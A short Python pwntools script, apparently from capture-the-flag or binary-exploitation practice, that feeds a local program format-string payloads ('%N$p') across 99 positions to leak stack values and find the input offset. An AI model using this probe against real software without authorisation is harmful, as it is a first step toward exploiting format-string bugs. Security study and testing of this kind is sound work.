#!/usr/bin/python3

from pwn import *

context.log_level = 'error'

for i in range(1,100):
    p = process("(PATH TO BINARY HERE)")
    payload = f'ABCDABCD.%{i}$p'
    p.sendline(payload)
    print(p.recv(),i)
    p.close()
